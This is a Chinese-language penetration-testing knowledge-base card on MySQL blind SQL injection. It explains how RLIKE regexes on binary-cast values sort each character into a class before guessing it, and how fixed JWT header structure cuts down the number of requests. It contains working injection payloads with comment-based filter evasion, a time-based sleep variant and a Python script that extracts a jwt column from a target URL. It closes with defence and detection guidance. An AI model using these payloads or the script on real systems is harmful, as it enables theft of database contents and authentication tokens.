---
id: web-generic-sqli-mysql-blind-rlike-binary-cast-class-extraction
title: MySQL 盲注用 CAST AS BINARY + RLIKE 正则判定字符类后分类猜解，并借 JWT 头部固定结构跳过前缀减少请求
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-blind-rlike-binary-cast-class-tree-jwt-header-extraction
tags:
- sqli
- blind
- boolean-blind
- time-blind
- mysql
- rlike
- binary-cast
- binary-search
- jwt
- efficiency
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1268
  verified_at: '2026-12-14T19:40:52+08:00'
  notes: 已对照原文全文与 12 张图核对：CAST(jwt AS BINARY) RLIKE '^.{i}[a-z]' 字符类判定、^.{11}[I/S/F/Q] 与 ^.{14}[I/M/U] 头部算法/位数映射、48-57/65-90/97-122 有序数组与平衡树构造、count==1 回显长文本 oracle、CASE WHEN rlike THEN sleep(2) 时间盲注变体均与原文图01-12一致。原文 getChar 为精确字符 RLIKE 类内线性扫描（图08），卡内已明确注明复杂度表述差距并将 PoC 骨架修正为区间正则二分，confidence medium 合理。原文无组件/版本信息，affected_versions 省略正确；无 sources 字段，domain=web 与 path 首段一致。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-blind-rlike-binary-cast-class-extraction/
draft: false
kb_aliases:
- RLIKE 盲注
- CAST AS BINARY 盲注
- 盲注字符类判定
- 平衡二叉树盲注
- JWT 盲注提取
- 盲注请求数优化
---

## 一句话结论

MySQL 布尔/时间盲注逐字符提取时，可用 `CAST((子查询) AS BINARY) RLIKE '^.{i}[a-z]'` 这类锚定正则先判定第 i 个字符属于哪个字符类（小写/大写/数字/`-`/`_`/`.`），再只在该类的有序字符集内猜解；若目标是 JWT，其头部 base64 前缀固定、第 11/14 位字符分别决定算法族与密钥位数，先确定这两点再只提取剩余部分，可显著减少请求数。

## 原理

- **RLIKE 位置锚定**：MySQL 的 `RLIKE` 支持正则，`^.{i}[a-z]` 表示从字符串开头跳过 i 个任意字符后紧跟一个小写字母，等价于对第 i 个字符（0-based）做字符类判断；把 `[a-z]` 换成 `[A-Z]`、`[0-9]`、`[-]`、`[_]`、`[.]` 即可枚举类别，每类 1 次请求。
- **CAST AS BINARY 的必要性**：MySQL 默认 collation 下字符串比较/正则不区分大小写，`'a'` 与 `'A'` 会被视为同类；`CAST(... AS BINARY)` 后按字节比较，大小写可区分，也能安全处理二进制数据。
- **分类后缩小字母表**：数字类 10 个、大写/小写各 26 个，分类后每字符的候选从约 95 个可打印 ASCII 降到 10–26 个；把有序数组（`48–57`、`65–90`、`97–122`）展开为猜解顺序即可。
- **平衡树/二分的前提**：原文把有序数组构造成平衡 BST 并按前序展开。需要区分两种实现：若每个节点都用「精确等于某字符」的正则判断，最坏仍要遍历该类全部字符，树只改变顺序、不降低请求数；要得到 O(log n) 必须用区间/前缀类比较（如 `[a-m]`）按 BST 下降。原文的复杂度表述与截图代码在这一步存在差距，实际收益主要来自字符类预判与 JWT 头部跳过。
- **JWT 头部结构捷径**：`{"alg":"HS256","typ":"JWT"}` 这类头部的 base64 前 11 个字符固定（如 `eyJhbGciOi`）；第 11 位字符 `I/S/F/Q` 分别表示 HMAC、RSA PKCS、ECDSA、RSA PSS，第 14 位字符 `I/M/U` 表示 256/384/512 位。因此识别算法只需对第 11、14 位各发少量请求，头部其余字符直接套已知模板，不必逐字符提取。
- **oracle**：布尔型可用响应内容/长度差异（示例 `count(*)==1` 时回显固定长文本，否则回显 `0`）；时间型用 `CASE WHEN (CAST(...) RLIKE '...') THEN sleep(2) ELSE null END` 以响应时长判定。

## 触发条件

- 注入点在 MySQL/MariaDB，可执行子查询并使用 `RLIKE`、`CAST`、`BINARY`，布尔或时间 oracle 稳定可区分。
- 待提取数据是已知结构（如 JWT）时才能利用固定前缀/字段位置；否则只能获得分类猜解的收益。
- 目标未过滤 `rlike`、`cast`、`binary` 等关键字，或可用 `/**/` 注释拼接绕过。

## 利用步骤

1. 确认 oracle 方向：发送恒真/恒假条件，记录响应内容、长度或耗时差异。
2. 若长度未知，先用 `length((子查询))` 二分确定长度。
3. 对第 i 个字符，依次发送 6 条字符类正则（`^.{i}[a-z]`、`[A-Z]`、`[0-9]`、`[-]`、`[_]`、`[.]`）确定类别。
4. 在该类别的有序数组内猜解：正确实现是用区间正则按平衡 BST 下降（如 `^.{i}[a-m]` 判真取左半），每字符约 log2(类大小) 次；若沿用原文的精确匹配脚本，则仍是类内线性扫描。
5. 若数据是 JWT：先提取第 11、14 位确定算法与密钥位数，套用对应头部模板，只从负载/签名部分继续提取。
6. 拼接输出；时间盲注只替换 oracle 判定方式，步骤不变。

## PoC

布尔型分类判定与精确匹配（MySQL）：

```sql
1/**/AND/**/(select/**/CAST(jwt/**/AS/**/BINARY)/**/rlike/**/'^.{11}[I]')
1/**/AND/**/(select/**/CAST(jwt/**/AS/**/BINARY)/**/rlike/**/'^.{12}[a-z]')
1/**/AND/**/(select/**/CAST(jwt/**/AS/**/BINARY)/**/rlike/**/'^.{12}[a]')
```

时间盲注变体：

```sql
1/**/AND/**/((select/**/case/**/when((/**/CAST(jwt/**/AS/**/BINARY)/**/rlike/**/'^.{12}[a-z]'))/**/then/**/sleep(2)/**/else/**/null/**/end))
```

按字符类做区间二分的脚本骨架（修正原文精确匹配为区间比较，才能真正 log 收敛）：

```python
import requests, string

URL = "http://target/index.php?pid="
CLASSES = [string.ascii_lowercase, string.ascii_uppercase, string.digits, "-", "_", "."]

def oracle(i, pattern):                      # pattern 为 RLIKE 的字符类，如 "[a-m]"
    payload = f"1/**/AND/**/(select/**/CAST(jwt/**/AS/**/BINARY)/**/rlike/**/'^.{{{i}}}{pattern}')"
    r = requests.get(URL + payload)
    return len(r.text) > 30                  # 按目标实际真值信号调整

def char_at(i):
    for cls in CLASSES:                      # 6 次请求确定类别
        if oracle(i, f"[{cls}]"):
            lo, hi = 0, len(cls) - 1
            while lo < hi:                   # 区间正则二分
                mid = (lo + hi) // 2
                if oracle(i, f"[{cls[lo]}-{cls[mid]}]"):
                    hi = mid
                else:
                    lo = mid + 1
            return cls[lo]
    return None
```

## 变体与关联

- **ascii 二分/按位与版本**：[[web-generic-sqli-blind-char-extraction-binary-bitwise-efficiency]]（用 `ascii(substr(...))` 比较或按位与，约 6.6/7 次每字符；本卡用 RLIKE+CAST 与字符类预判，适用于 ascii/substr 被过滤或需要大小写敏感/二进制比较的场景）。
- **RLIKE 其它用法**：[[web-generic-sqli-mysql-exp-710-boolean-oracle]]（rlike 十六进制正则滚动爆破 + exp 溢出 oracle）、[[web-generic-sqli-regexp-like-prefix-blind-backslash-escape-hex-login]]（REGEXP/LIKE 前缀匹配盲注）。
- **JWT 结构**：JWT 头部 base64 前缀与 `alg` 字段位置固定这一性质也可用于识别 token 类型；本卡只把它当作减少盲注请求的先验。
- **边界**：目标过滤 `rlike`/`cast` 时需换 `REGEXP`、`LIKE`、`ascii` 等原语；精确匹配逐字符扫描不会因树结构变成对数复杂度。

## 检测与防御

- **防御**：参数化查询/预编译，杜绝拼接；统一错误与空结果响应，避免真假条件产生可区分的内容/长度/耗时信号；对高频请求限速并启用 WAF 频率规则。
- **检测**：同一参数短时间大量请求且载荷含 `rlike`、`cast(...as binary)`、`^.{` 等模式；响应长度/耗时呈分类+二分的规律性变化；请求中出现 `sleep(` 与正则组合。
- **测试侧提醒**：本卡为授权测试环境的盲注提取方法，字符类与模板必须按目标数据实际结构确认。
